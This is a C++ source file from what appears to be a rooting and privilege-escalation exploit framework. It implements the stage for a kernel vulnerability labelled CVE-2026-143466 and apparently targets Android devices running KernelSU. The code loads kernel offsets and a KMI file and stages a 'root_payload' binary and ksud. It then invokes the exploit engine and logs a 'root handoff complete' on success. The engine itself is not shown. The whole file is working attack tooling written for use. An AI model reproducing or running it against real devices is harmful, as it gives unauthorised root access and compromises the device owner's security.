#include "session/backend/cve_2026_143466_backend.hpp"

#include "session/backend/cve_2026_143466/engine_params.h"
#include "support/logging.h"

#include <cstdio>
#include <cstring>
#include <string>
#include <unistd.h>

namespace lsprivilege::session::backend {
    namespace {
        bool valid_uar_config(const lspriv_uar143466_config &cfg) noexcept {
            const uint64_t *values = reinterpret_cast<const uint64_t *>(&cfg);
            const size_t count = sizeof(cfg) / sizeof(uint64_t);
            for (size_t i = 0; i < count; i++) {
                if (values[i] == 0) return false;
            }
            return true;
        }
    } // namespace

    template <class Middleware>
        requires std::same_as<Middleware, route::Cve2026_143466Policy>
    StageResult Cve2026_143466Policy::run(ExploitSession &session,
                                          const profile::kernel_offsets &decoded,
                                          const char *debug_dir, bool force_attack,
                                          VictimChain &chain) {
        (void) debug_dir;
        (void) force_attack;
        (void) chain;
        if (!valid_uar_config(decoded.uar143466)) {
            pr_warning("uar143466: incomplete kernel configuration in profile\n");
            return StageResult::CleanSkip;
        }
        lspriv_uar143466_engine_state *state = lspriv_uar143466_state();
        if (!state) return StageResult::Failed;
        std::memset(state, 0, sizeof(*state));
        const std::string dir = session.runtime.home_dir + "/uar143466";
        const std::string payload = dir + "/root_payload";
        const std::string marker = dir + "/ROOTED_FLAG";
        const std::string ksud = dir + "/ksud";
        const std::string kmi_file = dir + "/ksu_kmi";
        std::snprintf(state->payload_path, sizeof(state->payload_path), "%s",
                      payload.c_str());
        std::snprintf(state->marker_path, sizeof(state->marker_path), "%s",
                      marker.c_str());
        std::snprintf(state->ksud_path, sizeof(state->ksud_path), "%s",
                      ksud.c_str());
        if (::access(state->payload_path, X_OK) != 0) {
            pr_warning("uar143466: root_payload is missing at %s\n",
                     state->payload_path);
            return StageResult::CleanSkip;
        }
        if (::access(state->ksud_path, X_OK) != 0) {
            pr_warning("uar143466: ksud is missing at %s\n", state->ksud_path);
            return StageResult::CleanSkip;
        }
        FILE *kf = std::fopen(kmi_file.c_str(), "rb");
        if (!kf) {
            pr_warning("uar143466: ksud KMI file is missing at %s\n",
                       kmi_file.c_str());
            return StageResult::CleanSkip;
        }
        char kmi_buf[sizeof(state->ksu_kmi)] = {};
        const size_t kmi_read = std::fread(kmi_buf, 1, sizeof(kmi_buf) - 1, kf);
        std::fclose(kf);
        size_t kmi_len = kmi_read;
        while (kmi_len > 0 && (kmi_buf[kmi_len - 1] == '\n' ||
                               kmi_buf[kmi_len - 1] == '\r' ||
                               kmi_buf[kmi_len - 1] == ' ' ||
                               kmi_buf[kmi_len - 1] == '\t')) {
            kmi_len--;
        }
        if (kmi_len == 0) {
            pr_warning("uar143466: ksud KMI file is empty\n");
            return StageResult::CleanSkip;
        }
        std::memcpy(state->ksu_kmi, kmi_buf, kmi_len);
        state->ksu_kmi[kmi_len] = '\0';
        pr_info("uar143466: starting exploit with dynamically loaded profile\n");
        const int32_t rc = lspriv_uar143466_run();
        if (rc == 0) {
            pr_success("uar143466: root handoff complete\n");
            return StageResult::Done;
        }
        pr_warning("uar143466: exploit failed rc=%d\n", rc);
        return StageResult::Failed;
    }

    template StageResult Cve2026_143466Policy::run<route::Cve2026_143466Policy>(
            ExploitSession &, const profile::kernel_offsets &, const char *, bool,
            VictimChain &);
} // namespace lsprivilege::session::backend

extern "C" const lspriv_uar143466_config *lspriv_uar143466_cfg(void) {
    const auto &session = lsprivilege::session::g_exploit_session;
    if (!session.active_offsets) return nullptr;
    return &session.active_offsets->uar143466;
}

extern "C" lspriv_uar143466_engine_state *lspriv_uar143466_state(void) {
    return &lsprivilege::session::g_exploit_session.uar143466_state;
}

extern "C" const char *lspriv_uar143466_payload_path(void) {
    return lsprivilege::session::g_exploit_session.uar143466_state.payload_path;
}
